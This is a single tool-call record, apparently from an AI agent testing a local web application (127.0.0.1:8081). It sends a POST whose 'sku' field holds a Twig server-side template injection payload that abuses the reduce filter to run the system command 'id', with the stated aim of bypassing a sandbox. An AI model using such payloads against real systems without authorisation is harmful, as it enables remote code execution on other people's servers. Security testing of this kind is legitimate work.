# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试Twig 3.x reduce filter RCE payload绕过沙箱

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显命令执行结果或报错差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku={{['id','']|reduce('system')}}\u0026name=ssti_reduce_test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"human_readable_thought":"测试Twig 3.x reduce filter RCE payload绕过沙箱","identifier":"twig_ssti_reduce_rce_test","next_movements":[]}
```

